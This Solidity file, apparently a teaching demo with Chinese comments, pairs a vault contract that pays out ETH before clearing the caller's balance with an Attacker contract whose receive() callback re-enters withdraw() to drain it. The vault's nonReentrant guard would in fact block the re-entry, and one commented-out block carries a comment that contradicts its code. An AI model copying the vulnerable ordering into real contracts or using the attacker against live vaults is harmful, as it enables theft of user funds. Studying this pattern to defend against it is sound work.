// SPDX-License-Identifier: MIT
pragma solidity ^0.8;
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";


// 受攻击者合约
contract VulnerableVault is ReentrancyGuard {
    mapping(address => uint) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        require(balances[msg.sender] > 0, "No balance");

        // // byallan: 方式2:  更新余额（放在调用后，导致漏洞）
        // uint256 balance = balances[msg.sender] ;
        // balances[msg.sender] = 0;
        // // 发送 ETH（外部调用，容易被攻击者重入）
        // (bool success, ) = msg.sender.call{value: balance}("");
        // require(success, "Transfer failed");

        // 方式1: 漏洞
        // 发送 ETH（外部调用，容易被攻击者重入）
        (bool success, ) = msg.sender.call{value: balances[msg.sender]}("");
        require(success, "Transfer failed");

        // 更新余额（放在调用后，导致漏洞）
        balances[msg.sender] = 0;
    }
}

// 攻击者合约
contract Attacker {
    VulnerableVault public target;

    constructor(address _target) {
        target = VulnerableVault(_target);
    }

    // 回调函数，趁机再次提取
    receive() external payable {
        if (address(target).balance > 1 ether) {
            target.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need 1 ETH");
        target.deposit{value: 1 ether}();
        target.withdraw();
    }
}

